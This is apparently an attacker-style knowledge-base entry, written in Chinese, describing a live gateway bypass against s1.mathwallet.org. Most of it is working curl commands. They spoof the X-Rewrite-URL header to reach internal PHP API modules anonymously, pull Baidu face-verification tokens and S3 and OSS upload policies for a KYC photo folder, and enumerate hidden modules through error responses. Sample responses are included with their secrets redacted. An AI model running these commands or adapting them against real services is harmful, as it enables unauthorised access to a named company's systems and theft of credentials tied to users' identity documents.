# s1.mathwallet.org X-Rewrite-URL 头绕过网关路由（匿名触达内部 API 全部模块）

## 0. 一句话
前置 nginx 只把 `/apiTwitter/*` 反代给 PHP API 后端，但后端信任客户端可控的 `X-Rewrite-URL`。
在**任意** `/apiTwitter/*` 请求上附加该头，即可路由到任意 `<module>/<action>`，绕过"网关只暴露 Twitter 接口"的限制。

## 1. 前置条件
- HTTPS 可达 `s1.mathwallet.org`，**不需要**账号 / Cookie / Token / 签名头
- 实测环境：`s1.mathwallet.org -> 47.251.10.66`，`nginx/1.16.1` + `PHP/7.4.0`
- 该头**只在被 nginx 反代的 `/apiTwitter/*` 路径生效**；对 `/` 无效（仍 302）
- 域名正常解析即可（不需要像 cloud.mathwallet.org 那套做 DoH + IP/SNI 直连）
- 本机若有 HTTP 代理且按 Host 分流，先 `--noproxy '*'` 对照一次，避免代理页造成假阴性

## 2. 三发定型（必做，30 秒）
```bash
T=https://s1.mathwallet.org
B="$T/apiTwitter/login"

# a) 无头对照
curl -sk --http2 -D - "$B"
#   -> 200 / 93B
#   {"success":false,"data":{"errCode":0},"message":"您的请求无效。"}

# b) 带头（目标动作）
curl -sk --http2 -D - "$B" \
  -H 'X-Rewrite-URL: /apiTools/getBaiduFaceWebAccessToken'
#   -> 200 / ~1489B，success=true

# c) 换通用反代头做对照
curl -sk --http2 -D - "$B" \
  -H 'X-Original-URL: /apiTools/getOssUploadPolicy'
#   -> 200 / 93B（仍是登录错误）=> X-Original-URL 不生效
```
判据：不带 = 93B 固定错误；带 = 目标动作的真实 JSON。**先看 Content-Length**，
因为 Content-Type 一律是 `text/html; charset=UTF-8`（PHP 默认），只看 CT 会误判成 SPA 回落页。

## 3. 命令合集

```bash
T=https://s1.mathwallet.org
B="$T/apiTwitter/login"

# ① 百度云人脸/证件核验应用凭据（refresh_token + session_key，有效期 30 天）
curl -sk --http2 -D - "$B" \
  -H 'X-Rewrite-URL: /apiTools/getBaiduFaceWebAccessToken'

# ② AWS S3 直传策略：flag 必须放在真实 URL 的 query
curl -sk --http2 -D - "$B?flag=kyc" \
  -H 'X-Rewrite-URL: /apiTools/getOssUploadPolicy'

# ③ 不带 flag -> 另一套阿里 OSS 直传策略
curl -sk --http2 -D - "$B" \
  -H 'X-Rewrite-URL: /apiTools/getOssUploadPolicy'

# ④ 模块/动作探测（动作不存在时回显解析失败，见第 5 节）
curl -sk --http2 -D - "$B" \
  -H 'X-Rewrite-URL: /apiUser/getUserInfo'
```

## 4. 命中回显

1) 百度 AI（1489B）
```json
{"success":true,"data":{"refresh_token":"<REDACTED>","expires_in":2592000,
 "session_key":"<REDACTED>", "...":"...", "appid":10927320}}
```

2) AWS S3 POST policy（775B）
```json
{"acl":"private","key":"${filename}",
 "X-Amz-Credential":"<REDACTED_AK>/<yyyymmdd>/us-east-2/s3/aws4_request",
 "X-Amz-Algorithm":"AWS4-HMAC-SHA256",
 "X-Amz-Date":"<UTC>","X-Amz-Signature":"<64hex>",
 "Policy":"<base64>","serviceProvider":"aws-s3",
 "endpoint":"https://mathwallet-aws.s3.amazonaws.com","folder":"kycPhotos"}
```
`Policy` 解码后：`{"conditions":[{"acl":"private"},{"bucket":"mathwallet-aws"},
["starts-with","$key","kycPhotos/"], ...]}`，有效期约 60 秒。

3) 阿里 OSS 策略（728B）
```json
{"serviceProvider":"ali-oss","accessid":"<REDACTED>",
 "host":"https://oss-us-cdn.maiziqianbao.net/","dir":"jsupload/","...":"..."}
```

## 5. 探测与排错口径
- **头里只放路径**：`X-Rewrite-URL: /apiX/y?flag=kyc` 里的 query 会被丢弃，参数必须写在真实请求 URL 上
- 不存在的动作 → `{"success":false,...,"message":"无法解析请求 \"nope/nope9137\"。"}`
  → 后端按两段式 `module/action` 解析，这句话直接告诉你模块名是否被接受，是天然的探测 oracle
- 目标路径不在 `/apiTwitter/` 下 → 该头不生效（`/` 仍 302），不要把时间花在别的前缀上
- 看到 93B `您的请求无效。` → 头没带上 / 被中间层删了 / 打到了另一台实例
- 看到 HTML 大页面 → 多半是打到了前端站点或 CDN 回落，核对 Host 与响应头 `Server`/`X-Powered-By`

## 6. 已确认存在的模块面
`apiTools`、`apiUser`、`apiOrder`、`apiPay`、`apiSwap`、`apiApp` 等，
这些都不在 nginx 网关暴露路径里，只能通过该头触达。
枚举全量动作可基于第 5 节的解析错误回显做字典探测。

## 7. 与 cloud.mathwallet.org 的关系
同一套 PHP API 后端：`cloud.mathwallet.org/api/apiTools/getBaiduFaceWebAccessToken`
与 `.../getOssUploadPolicy` 同样零鉴权（见知识库 id=757 / id=752）。
s1 这条的价值在于：它是互联网上**另一条**零鉴权入口，且能触达网关未暴露的模块面。

## 8. 边界（与页面植入相关，已证否）
通过该头领到的 S3 策略**只能写不能读**：
- 匿名 GET 对象 → `403 AccessDenied`
- 重传带 `x-amz-acl: public-read` → `400 InvalidRequest: The x-amz-acl header is not supported`
因此这条路不能用来托管 HTML / 挂 iframe，详见 negative 条目 id=780。